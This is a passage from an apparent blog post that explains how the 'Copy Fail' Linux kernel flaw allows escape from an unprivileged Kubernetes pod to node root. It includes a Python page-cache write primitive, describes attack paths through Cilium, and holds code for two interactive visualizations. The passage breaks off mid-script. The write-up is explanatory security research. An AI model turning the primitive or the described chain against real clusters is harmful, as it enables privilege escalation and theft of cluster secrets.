---
title: "Copy Fail: From Unprivileged Pod to Kubernetes Node Root"
date: 2026-05-01T10:00:00+02:00
slug: copyfail-cve-2026-31431-kubernetes-escape
cover:
  image: /images/2026/05-copyfail/copyfail-escape.png
tags: [kubernetes, security, cve, linux, talos, cilium, container-escape]
---

> This article covers two complementary paths: the CNI wrapper staging chain, and the fully autonomous operator-SA compromise that eliminates the external trigger dependency. Both are proven on Talos Linux v1.12.4, Cilium v1.18.x, kernel 6.18.9.
>
> **Update (May 5th):** code and building blocks on GitHub: <https://github.com/clementnuss/copyfail-cve-exploits>
>
> **Update (December 2026):** I presented this work at
> [KCD Suisse Romande](/talks/) (slides on the talks page). This article now
> has two interactive visualizations (the page cache, and shared image layers),
> and a correction: the CNI plugin is executed by the container runtime, not by
> the kubelet.

## Context

I work at [PostFinance](https://www.postfinance.ch), where we run a
Kubernetes platform supporting banking workloads. Our production clusters run
Debian 12 with kernel 6.1.158+, which happens to be **not vulnerable** to
CVE-2026-31431 (more on that at the end).

A disclaimer: I'm not a security researcher. I'm a Kubernetes and Linux
systems engineer. I dived into the Copy Fail CVE for about 18 hours straight
to learn new stuff and understand how bad it really was. There might be a flaw
in my exploit chain, but I'm fairly confident it works.

When the CVE [dropped publicly](https://copy.fail) on April 29, I set out to
answer a question: **what does it take to go from an unprivileged pod to full
node root on a vulnerable Kubernetes cluster?**

The answer: stage the entire attack in under a second, then wait for the
target pod to restart. Everything except the restart trigger is fully
unprivileged and instantaneous.

**Update (May 5th, 2026):** I went further. The autonomously-achieved path
is now covered in this article: by corrupting the `cilium-operator` (not the
agent) via the same page cache primitive, we can extract its ServiceAccount
token and gain cluster-wide secret access — enough to trigger pod eviction
ourselves. The CNI-wrapper staging chain remains valid as the simpler (but
externally-dependent) path. Both are discussed below.

The entire exploit development — from understanding the primitive to writing
the C wrapper and staging the attack chain — was done with heavy use of
[OpenCode](https://github.com/anomalyco/opencode)/Claude Code with Claude as
a pair-programming partner. This article was also co-written that way.

Lab target: Talos Linux v1.12.4, kernel 6.18.9, Cilium v1.18.6 as CNI.

## The Vulnerability in 30 Seconds

[CVE-2026-31431](https://copy.fail) ("Copy Fail") is a logic flaw in the
Linux kernel's `AF_ALG` socket interface combined with `authencesn` (the AEAD
template for IPsec extended sequence numbers).

The result: **write 4 arbitrary bytes into the page cache of any readable
file**, without write permissions, without race conditions, in under 1 second.
The page cache change is invisible to on-disk checksums.

The core primitive in Python:

```python
def write_4bytes(fd, offset, data):
    assert len(data) == 4
    conn, h = make_conn()  # AF_ALG + authencesn(hmac(sha256),cbc(aes))
    count = offset + 4
    conn.sendmsg(
        [b"A" * 4 + data],
        [(h, 3, b'\x00' * 4), (h, 2, b'\x10' + b'\x00' * 19), (h, 4, b'\x08' + b'\x00' * 3)],
        32768,
    )
    r, w = os.pipe()
    os.splice(fd, w, count, offset_src=0)  # page cache pages enter pipe
    os.splice(r, conn.fileno(), count)      # pipe → AF_ALG TX SGL
    try:
        conn.recv(8 + offset)  # triggers authencesn decrypt → OOB write
    except Exception:
        pass
    os.close(r); os.close(w); conn.close()
```

Full technical details at the
[Xint writeup](https://xint.io/blog/copy-fail-linux-distributions).

## Background: Pages and the Page Cache

If "page cache" is a fuzzy term for you, this section is for you (it was for
me before this CVE).

Linux manages memory in 4 KiB **pages**. A process never sees physical RAM: it
uses virtual addresses, and its page table maps each virtual page to a
physical page frame, identified by its page frame number (PFN). When you run a
program like `cat`, its binary is not copied into the process: the kernel
**maps** the file, and the first access to each page triggers a page fault
that reads it from disk into a free frame.

That frame is now part of the **page cache**: the kernel's per-file index
(keyed by inode and page number) of file pages kept in RAM. A second `cat`
process doesn't read the disk again: its page table points to the very same
frames.

Copy Fail writes into those frames. The page is never marked dirty, so it is
never written back: the disk stays pristine, but every process mapping the
file sees, and executes, the modified bytes, until the page is evicted and
read from disk again.

Try it below: hover a virtual page of process A to fault it in, then click to
pin a position (or use the slider). Hit **Copy Fail** and watch both processes
see the change while the disk doesn't. Then evict the page and hover it again:
it comes back clean, likely in a different frame. Process A's addresses are
real (`setarch -R cat /proc/self/maps` on my laptop); the bytes are not.

<div class="cf-wide"><div class="pce" id="pce">
  <div class="pce-inspector" id="pce-insp"></div>
  <div class="pce-scroll"><svg viewBox="0 0 900 310" class="pce-svg" id="pce-svg"></svg></div>
  <div class="pce-controls">
    <button id="pce-cf"></button>
    <button id="pce-evict"></button>
    <button id="pce-reset">Reset</button>
    <label class="pce-offset">offset <input type="range" id="pce-off" min="0" max="4092" step="4"> <span class="pce-mono" id="pce-offv"></span></label>
  </div>
  <div class="pce-msg" id="pce-msg"></div>
</div></div>

<style>
.cf-wide { width: min(960px, calc(100vw - 32px)); position: relative; left: 50%; transform: translateX(-50%); margin: 1.5rem 0; }
.pce, .ovl { font-size: 13px; color: #333; background: #fff; border: 1px solid #e2e2e2; border-radius: 8px; padding: 10px; font-family: system-ui, sans-serif; }
.pce button, .ovl button { padding: 2px 10px; border: 1px solid #4338ca; border-radius: 4px; color: #4338ca; background: #fff; cursor: pointer; font-size: 12px; }
.pce button:hover, .ovl button:hover { background: #eef2ff; }
.pce-mono, .ovl-mono { font-family: "SFMono-Regular", Consolas, "Liberation Mono", monospace; }
.pce-inspector { display: flex; flex-wrap: wrap; align-items: baseline; gap: 6px; padding: 4px 8px; border: 1px solid #e2e2e2; border-radius: 6px; margin-bottom: 6px; min-height: 1.9em; }
.pce-off { color: #ea580c; font-weight: 700; }
.pce-dim { color: #888; }
.pce-arrow { color: #4338ca; }
.pce-bad { color: #c2410c; font-weight: 700; }
.pce-bytes { margin-left: auto; }
.pce-svg, .ovl-svg { width: 100%; min-width: 720px; display: block; }
.pce-scroll { overflow-x: auto; }
.pce-svg .t-title { font-size: 12px; font-weight: 700; fill: #000; }
.pce-svg .t-mono { font-size: 10.5px; fill: #333; font-family: "SFMono-Regular", Consolas, "Liberation Mono", monospace; }
.pce-svg .t-small { font-size: 10.5px; fill: #666; }
.pce-svg .t-legend { font-size: 9.5px; fill: #555; }
.pce-svg .hit { cursor: crosshair; }
.pce-svg text, .pce-svg line, .pce-svg path, .pce-svg .band { pointer-events: none; }
.pce-svg path { transition: d 0.6s ease, opacity 0.3s ease; }
.pce-svg .band { transform-box: fill-box; transform-origin: left center; }
.pce-svg rect { transition: fill 0.4s ease; }
.pce-controls { display: flex; flex-wrap: wrap; align-items: center; gap: 8px; margin-top: 6px; }
.pce-offset { display: flex; align-items: center; gap: 4px; color: #555; font-size: 12px; }
.pce-offset input { width: 120px; accent-color: #4338ca; }
.pce-msg { color: #555; font-size: 12px; margin-top: 4px; min-height: 1.3em; }
</style>

<script>
(function () {
  const NS = 'http://www.w3.org/2000/svg';
  const PAGE = 4096;
  const FILE_PAGES = [2, 3, 4, 5]; // the r-xp mapping of /usr/bin/cat starts at file offset 0x2000
  const INODE = 364135;
  // A: real addresses from `setarch -R cat /proc/self/maps` (ASLR off); B: a normal run, moved by ASLR
  const PROCS = [
    { id: 'A', name: 'process A · cat (pid 4211)', vbase: 0x555555556, y: 8 },
    { id: 'B', name: 'process B · cat (pid 4317)', vbase: 0x5612ab203, y: 162 },
  ];
  const PFN_BASE = 0x80a0e, COLS = 3, ROWS = 6;
  const PATTERN = ['de', 'ad', 'be', 'ef'];
  const PAYLOAD_LEN = 512; // 128 Copy Fail writes of 4 bytes
  const OTHERS = { 0: 'libc.so.6', 2: 'heap (anon)', 3: 'kubelet', 6: 'containerd', 8: 'libc.so.6',
    10: 'stack (anon)', 12: 'bash', 15: 'heap (anon)', 16: 'kubelet' };
  const ACCENT = '#4338ca';
  const START_MSG = 'cat is not in RAM yet: hover a virtual page to fault it in, click to pin a position';

  const frameOf = { 2: null, 3: null, 4: null, 5: null };
  const corrupt = {}; // slot -> start offset of the payload
  const fresh = new Set(); // slots whose payload band should animate in
  const sel = { proc: 'A', page: 3, offset: 0xa3c };
  let pinned = false, lastFreed = null, message = START_MSG;

  const hex = (n, w) => '0x' + n.toString(16).padStart(w || 0, '0');
  const pfn = (slot) => PFN_BASE + slot;
  const hue = (page) => 250 - (page - 2) * 30;
  const slotXY = (s) => ({ x: 330 + (s % COLS) * 87, y: 30 + Math.floor(s / COLS) * 45, w: 80, h: 40 });
  const rowY = (proc, i) => proc.y + 26 + i * 30;
  const fileRowY = (i) => 34 + i * 30;
  const curve = (x1, y1, x2, y2) => { const mx = (x1 + x2) / 2; return `M ${x1} ${y1} C ${mx} ${y1}, ${mx} ${y2}, ${x2} ${y2}`; };
  const present = (page) => frameOf[page] !== null;

  function slotLabel(slot) {
    const page = FILE_PAGES.find((p) => frameOf[p] === slot);
    if (page !== undefined) return { text: `cat · page ${page}`, page };
    if (OTHERS[slot]) return { text: OTHERS[slot] };
    return { text: 'free', free: true };
  }
  // fake but stable "machine code" bytes
  function diskByte(off) { return (Math.imul(off ^ 0x5bd1e995, 2654435761) >>> 24).toString(16).padStart(2, '0'); }
  function bytesAt(page, offset) {
    const slot = frameOf[page];
    const disk = [0, 1, 2, 3].map((k) => diskByte(page * PAGE + offset + k));
    const c = slot !== null ? corrupt[slot] : undefined;
    const hit = (pos) => c !== undefined && pos >= c && pos < c + PAYLOAD_LEN;
    const ram = disk.map((b, k) => (hit(offset + k) ? PATTERN[(offset + k - c) % PATTERN.length] : b));
    return { disk, ram, modified: hit(offset) };
  }

  const svg = document.getElementById('pce-svg');
  function mk(tag, attrs, parent) {
    const e = document.createElementNS(NS, tag);
    for (const k in attrs) e.setAttribute(k, attrs[k]);
    (parent || svg).appendChild(e);
    return e;
  }
  function set(e, attrs) { for (const k in attrs) attrs[k] === null ? e.removeAttribute(k) : e.setAttribute(k, attrs[k]); }
  function setD(path, d) { path.setAttribute('d', d); path.style.d = `path("${d}")`; }
  function offsetFromEvent(e) {
    const r = e.currentTarget.getBoundingClientRect();
    const frac = Math.min(Math.max((e.clientX - r.left) / r.width, 0), 0.999);
    return Math.floor(frac * PAGE) & ~3;
  }
  function hookRow(rect, procId, page) {
    rect.addEventListener('mousemove', (e) => { if (!pinned) select(procId(), page, offsetFromEvent(e)); });
    rect.addEventListener('click', (e) => { pinned = !pinned; if (pinned) select(procId(), page, offsetFromEvent(e)); else render(); });
  }

  // --- static structure, created once so transitions can run ---
  const gLinks = mk('g'), gCache = mk('g');
  const links = {}, cacheLinks = {};
  for (const proc of PROCS) FILE_PAGES.forEach((page, i) => {
    const y = rowY(proc, i) + 12;
    links[proc.id + page] = mk('path', { fill: 'none', d: curve(250, y, 250, y), opacity: 0 }, gLinks);
  });
  FILE_PAGES.forEach((page, i) => {
    const y = fileRowY(i) + 12;
    cacheLinks[page] = mk('path', { fill: 'none', 'stroke-dasharray': '4 3', d: curve(640, y, 640, y), opacity: 0 }, gCache);
  });

  const rows = {};
  for (const proc of PROCS) {
    mk('rect', { x: 8, y: proc.y, width: 250, height: 146, rx: 6, fill: '#fff', stroke: '#d4d4d4' });
    mk('text', { x: 18, y: proc.y + 17, class: 't-title' }).textContent = proc.name;
    FILE_PAGES.forEach((page, i) => {
      const y = rowY(proc, i);
      const r = {};
      r.rect = mk('rect', { x: 18, y, width: 232, height: 24, rx: 3, 'stroke-width': 1.5, class: 'hit' });
      hookRow(r.rect, () => proc.id, page);
      const t = mk('text', { x: 26, y: y + 16, class: 't-mono' });
      t.textContent = hex(proc.vbase + i);
      mk('tspan', { fill: '#9a9a9a' }, t).textContent = '000';
      r.status = mk('text', { x: 242, y: y + 16, 'text-anchor': 'end', class: 't-small' });
      r.band = mk('rect', { y, height: 24, width: (PAYLOAD_LEN / PAGE) * 232, fill: '#ea580c', 'fill-opacity': 0.85, stroke: '#c2410c', class: 'band', display: 'none' });
      r.marker = mk('line', { y1: y, y2: y + 24, stroke: ACCENT, display: 'none' });
      rows[proc.id + page] = r;
    });
  }

  mk('text', { x: 330, y: 20, class: 't-title' }).textContent = "physical RAM · coloured = cat's page cache";
  const slots = [];
  for (let s = 0; s < COLS * ROWS; s++) {
    const f = slotXY(s), o = {};
    o.rect = mk('rect', { x: f.x, y: f.y, width: f.w, height: f.h, rx: 4 });
    mk('text', { x: f.x + 6, y: f.y + 14, class: 't-mono' }).textContent = hex(pfn(s));
    o.label = mk('text', { x: f.x + 6, y: f.y + 30, class: 't-small' });
    o.band = mk('rect', { x: f.x, y: f.y, height: f.h, width: (PAYLOAD_LEN / PAGE) * f.w, fill: '#ea580c', 'fill-opacity': 0.85, stroke: '#c2410c', class: 'band', display: 'none' });
    o.marker = mk('line', { y1: f.y, y2: f.y + f.h, stroke: ACCENT, display: 'none' });
    slots.push(o);
  }

  mk('text', { x: 640, y: 20, class: 't-title' }).textContent = '/usr/bin/cat on disk (the original)';
  const disk = {};
  FILE_PAGES.forEach((page, i) => {
    const y = fileRowY(i), o = {};
    o.rect = mk('rect', { x: 640, y, width: 250, height: 24, rx: 3, fill: `hsl(${hue(page)}, 60%, 93%)`, 'stroke-width': 1.5, class: 'hit' });
    hookRow(o.rect, () => sel.proc, page);
    const t = mk('text', { x: 648, y: y + 16, class: 't-small' });
    t.textContent = `page ${page} · `;
    mk('tspan', { class: 't-mono' }, t).textContent = `${hex(page * PAGE, 4)}–${hex(page * PAGE + PAGE - 1, 4)}`;
    o.marker = mk('line', { y1: y, y2: y + 24, stroke: ACCENT, display: 'none' });
    disk[page] = o;
  });
  mk('rect', { x: 640, y: 162, width: 250, height: 146, rx: 6, fill: '#fff', stroke: '#d4d4d4' });
  mk('text', { x: 650, y: 181, class: 't-title' }).textContent = `page cache index · inode ${INODE}`;
  const idx = {};
  FILE_PAGES.forEach((page, i) => { idx[page] = mk('text', { x: 650, y: 200 + i * 19, class: 't-mono' }); });
  mk('line', { x1: 650, x2: 880, y1: 268, y2: 268, stroke: '#e5e5e5' });
  mk('line', { x1: 650, x2: 672, y1: 281, y2: 281, stroke: '#555', 'stroke-width': 1.5 });
  mk('text', { x: 678, y: 284, class: 't-legend' }).textContent = 'page table: virtual page → physical page';
  mk('line', { x1: 650, x2: 672, y1: 295, y2: 295, stroke: '#555', 'stroke-width': 1.5, 'stroke-dasharray': '4 3' });
  mk('text', { x: 678, y: 298, class: 't-legend' }).textContent = 'backed by the file: re-read only if dropped';

  const insp = document.getElementById('pce-insp');
  const btnCf = document.getElementById('pce-cf'), btnEv = document.getElementById('pce-evict');
  const slider = document.getElementById('pce-off'), offv = document.getElementById('pce-offv');
  const msg = document.getElementById('pce-msg');

  function animateBand(band) {
    band.style.transition = 'none';
    band.style.transform = 'scaleX(0)';
    band.getBoundingClientRect();
    band.style.transition = 'transform 0.8s ease';
    band.style.transform = 'scaleX(1)';
  }
  function placeMarker(line, x, w, on) {
    if (!on) return set(line, { display: 'none' });
    const mx = x + (sel.offset / PAGE) * w;
    set(line, { display: null, x1: mx, x2: mx, 'stroke-width': pinned ? 2.5 : 1.5 });
  }
  function placeBand(band, x, w, slot) {
    const c = slot === null ? undefined : corrupt[slot];
    if (c === undefined) return set(band, { display: 'none' });
    set(band, { display: null, x: x + (c / PAGE) * w });
    if (fresh.has(slot)) animateBand(band);
  }

  function render() {
    for (const proc of PROCS) FILE_PAGES.forEach((page, i) => {
      const slot = frameOf[page], active = sel.page === page;
      const l = links[proc.id + page];
      if (slot === null) set(l, { opacity: 0 });
      else {
        const f = slotXY(slot);
        setD(l, curve(250, rowY(proc, i) + 12, f.x, f.y + f.h / 2));
        set(l, { stroke: `hsl(${hue(page)}, 55%, 45%)`, 'stroke-width': active ? 2.2 : 1, opacity: active ? 0.95 : 0.3 });
      }
      const r = rows[proc.id + page];
      set(r.rect, { fill: slot === null ? '#f3f3f3' : `hsl(${hue(page)}, 60%, 93%)`, stroke: sel.proc === proc.id && active ? ACCENT : 'transparent' });
      r.status.textContent = slot === null ? 'not present' : `page ${page}`;
      placeBand(r.band, 18, 232, slot);
      placeMarker(r.marker, 18, 232, active);
    });
    FILE_PAGES.forEach((page, i) => {
      const slot = frameOf[page], active = sel.page === page, l = cacheLinks[page];
      if (slot === null) set(l, { opacity: 0 });
      else {
        const f = slotXY(slot);
        setD(l, curve(f.x + f.w, f.y + f.h / 2, 640, fileRowY(i) + 12));
        set(l, { stroke: `hsl(${hue(page)}, 55%, 45%)`, 'stroke-width': active ? 2 : 1, opacity: active ? 0.9 : 0.3 });
      }
      set(disk[page].rect, { stroke: active ? ACCENT : 'transparent' });
      placeMarker(disk[page].marker, 640, 250, active);
      idx[page].textContent = `page ${page} → ${slot === null ? 'not cached' : 'PFN ' + hex(pfn(slot))}`;
      set(idx[page], { 'font-weight': active ? 700 : 400 });
    });
    slots.forEach((o, s) => {
      const lab = slotLabel(s), f = slotXY(s), mine = lab.page !== undefined;
      set(o.rect, {
        fill: mine ? `hsl(${hue(lab.page)}, 60%, 90%)` : lab.free ? '#fff' : '#ececec',
        stroke: mine && lab.page === sel.page ? ACCENT : '#d4d4d4',
        'stroke-dasharray': lab.free ? '3 3' : null,
      });
      o.label.textContent = lab.text;
      placeBand(o.band, f.x, f.w, mine ? s : null);
      placeMarker(o.marker, f.x, f.w, mine && lab.page === sel.page);
    });
    fresh.clear();

    const proc = PROCS.find((p) => p.id === sel.proc);
    const slot = frameOf[sel.page], b = bytesAt(sel.page, sel.offset);
    const off = sel.offset.toString(16).padStart(3, '0');
    insp.innerHTML =
      `<span class="pce-mono">vaddr <b>${hex(proc.vbase + FILE_PAGES.indexOf(sel.page))}</b><span class="pce-off">${off}</span></span>` +
      `<span class="pce-dim">page + offset</span>` +
      (slot !== null
        ? `<span class="pce-arrow">→</span><span class="pce-mono">PFN <b>${hex(pfn(slot))}</b></span><span class="pce-arrow">→</span><span class="pce-mono">${hex(pfn(slot) * PAGE + sel.offset)}</span>`
        : `<span class="pce-bad">not in RAM</span>`) +
      `<span class="pce-arrow">←</span><span class="pce-mono">file ${hex(sel.page * PAGE + sel.offset, 4)}</span>` +
      `<span class="pce-bytes pce-mono"><span class="${b.modified ? 'pce-bad' : ''}">RAM ${slot !== null ? b.ram.join(' ') : '–'}</span> · disk ${b.disk.join(' ')}</span>`;
    btnCf.textContent = `Copy Fail: ${PAYLOAD_LEN / 4} × ${PATTERN.join(' ')}`;
    btnEv.textContent = `Evict page ${sel.page}`;
    slider.value = sel.offset;
    offv.textContent = '0x' + off;
    msg.textContent = message;
  }

  function select(procId, page, offset) {
    Object.assign(sel, { proc: procId, page, offset });
    if (!present(page)) pageFault(page);
    render();
  }
  function pageFault(page) {
    const used = new Set([...Object.keys(OTHERS).map(Number), ...Object.values(frameOf).filter((v) => v !== null)]);
    let free = [...Array(COLS * ROWS).keys()].filter((s) => !used.has(s));
    if (free.length > 1) free = free.filter((s) => s !== lastFreed);
    if (!free.length) return;
    const slot = free[Math.floor(Math.random() * free.length)];
    frameOf[page] = slot;
    message = `page fault: page ${page} read from disk into PFN ${hex(pfn(slot))}`;
  }
  btnCf.addEventListener('click', () => {
    const slot = frameOf[sel.page];
    if (slot === null) { message = 'this page is not in RAM: hover it first'; return render(); }
    corrupt[slot] = Math.min(sel.offset, PAGE - PAYLOAD_LEN);
    fresh.add(slot);
    message = `PFN ${hex(pfn(slot))}: ${PAYLOAD_LEN / 4} writes, seen by every process mapping the file, not by the disk`;
    render();
  });
  btnEv.addEventListener('click', () => {
    const slot = frameOf[sel.page];
    if (slot === null) return;
    delete corrupt[slot];
    frameOf[sel.page] = null;
    lastFreed = slot;
    message = `PFN ${hex(pfn(slot))} dropped: clean page, no writeback. Hover it again: a fresh copy from disk`;
    render();
  });
  document.getElementById('pce-reset').addEventListener('click', () => {
    for (const p of FILE_PAGES) frameOf[p] = null;
    for (const k of Object.keys(corrupt)) delete corrupt[k];
    Object.assign(sel, { proc: 'A', page: 3, offset: 0xa3c });
    pinned = false; lastFreed = null; message = START_MSG;
    render();
  });
  slider.addEventListener('input', (e) => { pinned = true; select(sel.proc, sel.page, Number(e.target.value)); });
  render();
})();
</script>

## Key Insight: Page Cache is Shared Across Containers

The Linux page cache is **not namespaced**. All containers using the same OCI
image layer share the same overlayfs lower-layer inodes — and therefore the
same kernel page cache entries.

This means: an unprivileged pod based on the Cilium image can corrupt any
readable file in that image, and the Cilium DaemonSet pod on the same node
will see the corrupted content when it next reads that file.

No write permission needed. No privilege required. Just `open(path, O_RDONLY)`
and the write primitive.

Here is the same idea with two pods built `FROM alpine:latest`. Hover a file
to see which layer it comes from. A **normal write** triggers an overlayfs
copy-up: `my-app` gets a private copy in its upper dir, and `node-agent` is
untouched. That's the isolation we expect. **Copy Fail** bypasses it: nothing
is written through the filesystem, so there is no copy-up, and the shared
layer's cached pages change for every container using them.

<div class="cf-wide"><div class="ovl" id="ovl">
  <div class="pce-inspector" id="ovl-insp"></div>
  <div class="pce-scroll"><svg viewBox="0 0 900 314" class="ovl-svg" id="ovl-svg"></svg></div>
  <div class="pce-controls">
    <button id="ovl-write">my-app: normal write</button>
    <button id="ovl-cf">my-app: Copy Fail</button>
    <button id="ovl-reset">Reset</button>
  </div>
  <div class="pce-msg" id="ovl-msg"></div>
</div></div>

<style>
.ovl-svg .t-title { font-size: 12px; font-weight: 700; fill: #000; }
.ovl-svg .t-small { font-size: 10px; fill: #777; }
.ovl-svg .t-layer { font-size: 10px; font-weight: 700; }
.ovl-svg .t-mono { font-size: 10.5px; fill: #333; font-family: "SFMono-Regular", Consolas, "Liberation Mono", monospace; }
.ovl-svg .t-tag { font-size: 9px; font-weight: 700; }
.ovl-svg .t-bad { font-size: 9.5px; font-weight: 700; fill: #c2410c; }
.ovl-svg text, .ovl-svg path { pointer-events: none; }
.ovl-svg path { transition: d 0.6s ease, opacity 0.3s ease; }
.ovl-svg rect { transition: fill 0.4s ease; }
.ovl-svg .hit { cursor: pointer; }
.ovl-shared { color: #c2410c; font-weight: 700; }
</style>

<script>
(function () {
  const NS = 'http://www.w3.org/2000/svg';
  const BASE = 'base', OWN = 'own', UPPER = 'upper';
  // illustrative inode numbers; in alpine, /bin/sh and most commands are symlinks to busybox
  const BUSYBOX_INODE = 1042, COPY_INODE = 61120;
  const BASE_FILES = [
    { path: '/bin/busybox', inode: BUSYBOX_INODE },
    { path: '/etc/os-release', inode: 1077 },
    { path: '/lib/ld-musl-x86_64.so.1', inode: 1093 },
  ];
  const CONTAINERS = [
    { id: 'app', name: 'my-app', sub: 'compromised', x: 8, own: { path: '/app/server', inode: 52011 }, upper: { path: '/tmp/cache', inode: 61007 } },
    { id: 'agent', name: 'node-agent', sub: 'privileged', x: 472, own: { path: '/agent/run', inode: 52230 }, upper: { path: '/var/log/agent.log', inode: 61342 } },
  ];
  const PANEL_W = 420;
  const ROW_Y = (i) => 50 + i * 22;
  const BASE_BOX = { x: 240, y: 214, width: 420, height: 96 };
  const COLORS = { [BASE]: '#4338ca', [OWN]: '#6b7280', [UPPER]: '#0f766e' };
  const TINT = { [BASE]: '#eef0fb', [OWN]: '#f1f1f1', [UPPER]: '#e9f5f3' };
  const TINT_LIT = { [BASE]: '#dcdff6', [OWN]: '#e2e2e2', [UPPER]: '#d3ebe6' };
  const START_MSG = 'hover a file to see which layer it comes from';

  let copiedUp = false, message = START_MSG;
  const corrupt = { base: false, copy: false };
  const sel = { cid: 'app', row: 1 };

  function rows(c) {
    const bbox = c.id === 'app' && copiedUp
      ? { src: UPPER, inode: COPY_INODE, corrupted: corrupt.copy }
      : { src: BASE, inode: BUSYBOX_INODE, corrupted: corrupt.base };
    return [
      Object.assign({ path: '/bin/sh', link: 'busybox', key: '/bin/busybox' }, bbox),
      Object.assign({ path: '/bin/busybox', key: '/bin/busybox' }, bbox),
      { path: '/lib/ld-musl-x86_64.so.1', src: BASE, inode: 1093, key: '/lib/ld-musl-x86_64.so.1' },
      { path: c.own.path, src: OWN, inode: c.own.inode, key: c.own.path },
      { path: c.upper.path, src: UPPER, inode: c.upper.inode, key: c.upper.path },
    ];
  }
  const tag = (c, row) => (row.src === BASE ? 'alpine' : row.src === OWN ? c.name : 'upper');
  const upperBox = (c) => ({ x: c.x + 236, y: 42, width: 176, height: 64 });
  const ownBox = (c) => ({ x: c.x + 236, y: 114, width: 176, height: 46 });
  function target(c, row, i) {
    const y = ROW_Y(i) + 9;
    if (row.src === BASE) {
      const tx = c.id === 'app' ? BASE_BOX.x + 90 : BASE_BOX.x + BASE_BOX.width - 90;
      return `M ${c.x + 222} ${y} C ${c.x + 232} ${y}, ${tx} ${BASE_BOX.y - 60}, ${tx} ${BASE_BOX.y}`;
    }
    const b = row.src === OWN ? ownBox(c) : upperBox(c);
    const ty = b.y + b.height / 2;
    return `M ${c.x + 222} ${y} C ${c.x + 229} ${y}, ${b.x - 7} ${ty}, ${b.x} ${ty}`;
  }
  function isLit(c, row) {
    const sc = CONTAINERS.find((k) => k.id === sel.cid), sr = rows(sc)[sel.row];
    if (c.id === sc.id) return row.key === sr.key;
    return sr.src === BASE && row.src === BASE && row.key === sr.key;
  }

  const svg = document.getElementById('ovl-svg');
  function mk(tag, attrs, parent) {
    const e = document.createElementNS(NS, tag);
    for (const k in attrs) e.setAttribute(k, attrs[k]);
    (parent || svg).appendChild(e);
    return e;
  }
  function set(e, attrs) { for (const k in attrs) attrs[k] === null ? e.removeAttribute(k) : e.setAttribute(k, attrs[k]); }
  function setD(p, d) { p.setAttribute('d', d); p.style.d = `path("${d}")`; }

  const els = {};
  for (const c of CONTAINERS) {
    const o = { links: [], rows: [] };
    mk('rect', { x: c.x, y: 2, width: PANEL_W, height: 164, rx: 6, fill: '#fff', stroke: c.id === 'agent' ? '#ea580c' : '#d4d4d4' });
    mk('text', { x: c.x + 10, y: 20, class: 't-title' }).textContent = c.name;
    mk('text', { x: c.x + 10 + c.name.length * 7.4 + 8, y: 20, class: 't-small' }).textContent = c.sub;
    mk('text', { x: c.x + 10, y: 38, class: 't-small' }).textContent = 'merged view: what the container sees';
    for (let i = 0; i < 5; i++) o.links.push(mk('path', { fill: 'none' }));
    for (let i = 0; i < 5; i++) {
      const r = {};
      r.rect = mk('rect', { x: c.x + 8, y: ROW_Y(i), width: 214, height: 18, rx: 3, class: 'hit' });
      r.rect.addEventListener('mouseenter', () => { sel.cid = c.id; sel.row = i; render(); });
      r.stripe = mk('rect', { x: c.x + 8, y: ROW_Y(i), width: 3, height: 18, rx: 1 });
      r.text = mk('text', { x: c.x + 15, y: ROW_Y(i) + 13, class: 't-mono' });
      r.tag = mk('text', { x: c.x + 216, y: ROW_Y(i) + 13, 'text-anchor': 'end' });
      o.rows.push(r);
    }
    const ub = upperBox(c);
    mk('rect', Object.assign({ rx: 4, fill: '#f0f7f6', stroke: '#0f766e', 'stroke-dasharray': '3 2' }, ub));
    mk('text', { x: ub.x + 8, y: ub.y + 14, class: 't-layer', fill: '#0f766e' }).textContent = 'upper dir · writable, private';
    mk('text', { x: ub.x + 8, y: ub.y + 32, class: 't-mono' }).textContent = c.upper.path;
    o.copy = mk('text', { x: ub.x + 8, y: ub.y + 50, class: 't-mono', display: 'none' });
    const ob = ownBox(c);
    mk('rect', Object.assign({ rx: 4, fill: '#f5f5f5', stroke: '#9ca3af' }, ob));
    mk('text', { x: ob.x + 8, y: ob.y + 14, class: 't-layer', fill: '#4b5563' }).textContent = `${c.name} layer · read-only`;
    mk('text', { x: ob.x + 8, y: ob.y + 32, class: 't-mono' }).textContent = c.own.path;
    els[c.id] = o;
  }
  mk('rect', Object.assign({ rx: 6, fill: '#f3f4fd', stroke: '#4338ca', 'stroke-width': 1.5 }, BASE_BOX));
  mk('text', { x: BASE_BOX.x + 12, y: BASE_BOX.y + 18, class: 't-title', fill: '#4338ca' }).textContent = 'alpine:latest layer · read-only, shared';
  mk('text', { x: BASE_BOX.x + BASE_BOX.width - 12, y: BASE_BOX.y + 18, 'text-anchor': 'end', class: 't-small' }).textContent = 'stored once on the node';
  BASE_FILES.forEach((f, i) => {
    mk('text', { x: BASE_BOX.x + 12, y: BASE_BOX.y + 40 + i * 18, class: 't-mono' }).textContent = f.path;
    mk('text', { x: BASE_BOX.x + 220, y: BASE_BOX.y + 40 + i * 18, class: 't-mono', fill: '#888' }).textContent = `inode ${f.inode}`;
  });
  mk('text', { x: BASE_BOX.x + 306, y: BASE_BOX.y + 40, class: 't-small' }).textContent = 'pages';
  const pages = [];
  for (let k = 0; k < 5; k++) pages.push(mk('rect', { x: BASE_BOX.x + 336 + k * 14, y: BASE_BOX.y + 31, width: 11, height: 11, rx: 2 }));

  const insp = document.getElementById('ovl-insp'), msg = document.getElementById('ovl-msg');

  function render() {
    for (const c of CONTAINERS) {
      const o = els[c.id];
      rows(c).forEach((row, i) => {
        const lit = isLit(c, row), r = o.rows[i], col = COLORS[row.src];
        setD(o.links[i], target(c, row, i));
        set(o.links[i], { stroke: col, 'stroke-width': lit ? 2.2 : 1.2, opacity: lit ? 0.9 : 0.45 });
        set(r.rect, { fill: row.corrupted ? '#fde3d3' : lit ? TINT_LIT[row.src] : TINT[row.src], stroke: lit ? col : 'transparent' });
        set(r.stripe, { fill: col });
        r.text.textContent = row.path;
        if (row.link) mk('tspan', { fill: '#9a9a9a' }, r.text).textContent = ` → ${row.link}`;
        r.tag.textContent = row.corrupted ? 'corrupted' : tag(c, row);
        set(r.tag, { class: row.corrupted ? 't-bad' : 't-tag', fill: row.corrupted ? '#c2410c' : col });
      });
      if (c.id === 'app' && copiedUp) {
        set(o.copy, { display: null, fill: corrupt.copy ? '#c2410c' : '#333' });
        o.copy.textContent = '/bin/busybox ';
        mk('tspan', { fill: '#0f766e' }, o.copy).textContent = '(copy-up)';
      } else set(o.copy, { display: 'none' });
    }
    pages.forEach((p, k) => set(p, { fill: corrupt.base && k === 2 ? '#ea580c' : '#d6d9f3' }));

    const c = CONTAINERS.find((k) => k.id === sel.cid), row = rows(c)[sel.row];
    const other = CONTAINERS.find((k) => k.id !== c.id);
